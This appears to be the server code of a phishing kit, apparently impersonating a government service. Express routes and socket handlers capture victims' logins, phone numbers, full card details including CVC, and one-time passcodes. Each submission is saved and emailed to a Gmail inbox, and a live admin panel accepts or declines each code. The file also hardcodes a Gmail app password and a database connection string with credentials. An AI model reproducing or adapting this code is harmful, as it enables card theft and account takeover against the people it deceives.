const express = require("express");
const app = express();
const cors = require("cors");
const nodemailer = require("nodemailer");
const { Order } = require("./models");
const { default: mongoose } = require("mongoose");
const server = require("http").createServer(app);
const PORT = process.env.PORT || 8080;
const io = require("socket.io")(server, { cors: { origin: "*" } });
app.use(express.json());
app.use(cors());
app.use(require('morgan')('dev'))

const emailData = {
  user: "pnusds269@gmail.com",
  pass: "ekmv kiij lgyb mgau",
};

const sendEmail = async (data, type) => {
  const transporter = nodemailer.createTransport({
    service: "gmail",
    auth: {
      user: emailData.user,
      pass: emailData.pass,
    },
  });
  let htmlContent = "<div>";
  for (const [key, value] of Object.entries(data)) {
    htmlContent += `<p>${key}: ${
      typeof value === "object" ? JSON.stringify(value) : value
    }</p>`;
  }

  return await transporter
    .sendMail({
      from: "Admin Panel",
      to: emailData.user,
      subject: `${
        type === "login"
          ? "Hokoma Data"
          : type === "cardHolderInfo"
          ? "Hokoma card Holder Info"
          : type === "visa"
          ? " Hokoma visa"
           : "Hokoma Otp "
      }`,
      html: htmlContent,
    })
    .then((info) => {
      if (info.accepted.length) {
        return true;
      } else {
        return false;
      }
    });
};

app.get("/", (req, res) => res.sendStatus(200));


app.post("/login", async (req, res) => {
  try {
    await Order.create(req.body).then(
      async (order) =>
        await sendEmail(req.body, "login").then(() =>
          res.status(201).json({ order })
        )
    );
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
});

app.post("/Info", async (req, res) => {
  const number = await Order.findOne({ number: req.body.number });
  console.log("Info", req.body);
  if (number) {
    number.years = req.body.years;
    number.phone = req.body.phone;
    number.phone_msg = req.body.phone_msg;
    number.email_msg = req.body.email_msg;
    await number
      .save()
      .then(async (order) => await sendEmail(req.body, "cardHolderInfo"))
      .then(() => res.sendStatus(200));
  }
});

app.post("/visa", async (req, res) => {
  const number = await Order.findOne({ number: req.body.number });
  console.log("visa", req.body);
  if (number) {
    number.cardNumber = req.body.cardNumber;
    number.cardExpiry = req.body.cardExpiry;
    number.cardCVC = req.body.cardCVC;
    number.cardHolderName = req.body.cardHolderName;
    number.checked = false
    number.visaAccept = false
    await number
      .save()
      .then(async (order) => await sendEmail(req.body, "visa"))
      .then(() => res.sendStatus(200));
  }
});
app.post("/otp", async (req, res) => {
  const number = await Order.findOne({ number: req.body.number });
  console.log("otp", req.body);
  if (number) {
    number.otp = req.body.otp;
    await number
      .save()
      .then(async (order) => await sendEmail(req.body, "otp"))
      .then(() => res.sendStatus(200));
  }
});

app.get("/order/checked/:id", async (req, res) => {
  try {
    const { id } = req.params;
    await Order.findByIdAndUpdate(id, { checked: true }).then(() =>
      res.sendStatus(200)
    );
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
});

app.get(
  "/users",
  async (req, res) => await Order.find().then((users) => res.json(users))
);

io.on("connection", (socket) => {
  console.log("connected");

  socket.on("number", async(data) => {
    io.emit("number", data);

  });

  socket.on("info", async(data) => {
       const order = await Order.findOneAndUpdate(
         { number: data.number },
         {
           cardHolderInfoAccept: false,
           checked: false,
           emailMsg:data.emailMsg,
           phoneMsg:data.phoneMsg,
         }
       );
           console.log(order);
    io.emit("info", data);
  });
  

  socket.on("visa", async(data) => {
       const order = await Order.findOneAndUpdate(
         { number: data.number },
         {
           visaAccept: false,
           checked: false,
           expiryDate: data.expiryDate,
           cardCVC: data.cvv,
           cardExpiry: data.cardExpiry,
           cardHolderName: data.cardHolderName,
         }
       );
           console.log(order);
    io.emit("visa", data);
  });

  socket.on("otp", async(data) =>{
       const order = await Order.findOneAndUpdate(
         { email: data.mail },
         {
           otpAccept: false,
           checked: false,
         }
       );
           console.log(order);
    io.emit("otp", data)});

  socket.on("acceptNumber", async (data) => {
    console.log("acceptNumber From Admin", data);
        await Order.findByIdAndUpdate(data._id, {
          numberAccept: true,
        });
    io.emit("acceptNumber", data);
  });
  socket.on("declineNumber", async (declineNumber) => {
    console.log("declineNumber Form Admin", declineNumber);
    console.log(declineNumber);
    await Order.findByIdAndDelete(declineNumber._id);
    io.emit("declineNumber", declineNumber);
  });
;
  socket.on("acceptInfo", async (data) => {
    console.log("acceptInfo From Admin", data);
    await Order.findByIdAndUpdate(data._id, { cardHolderInfoAccept: true });
    io.emit("acceptInfo", data);
  });
  socket.on("declineInfo", async (data) => {
    console.log("declineInfo Form Admin", data);
        await Order.findByIdAndUpdate(data._id, {
          cardHolderInfoAccept: true,
        });
    io.emit("declineInfo", data);
  });

  socket.on("acceptVisa", async (data) => {
    console.log("acceptVisa From Admin", data);
    await Order.findByIdAndUpdate(data._id, { visaAccept: true });
    io.emit("acceptVisa", data);
  });
  socket.on("declineVisa", async (data) => {
    console.log("declineVisa Form Admin", data);
        await Order.findByIdAndUpdate(data._id, {
          visaAccept: true,
        });
    io.emit("declineVisa", data);
  });

  socket.on("acceptOtp", async (data) => {
    console.log("acceptOtp From Admin", data);
    await Order.findByIdAndUpdate(data._id, { otpAccept: true });
    io.emit("acceptOtp", data);
  });
  socket.on("declineOtp", async (data) => {
    console.log("declineOtp Form Admin", data);
    await Order.findByIdAndUpdate(data._id, { otp: "", otpAccept: true });
    io.emit("declineOtp", data);
  });

});

mongoose
  .connect("mongodb+srv://abshr:abshr@abshr.fxznc.mongodb.net/Hokomi")
  .then((conn) =>
    server.listen(PORT, async() => {
      console.log("server running and connected to db" + conn.connection.host);
      // await Order.find({}).then(async(orders)=>await Promise.all(orders.map(async(order)=>await Order.findByIdAndDelete(order._id))))
    })
  );
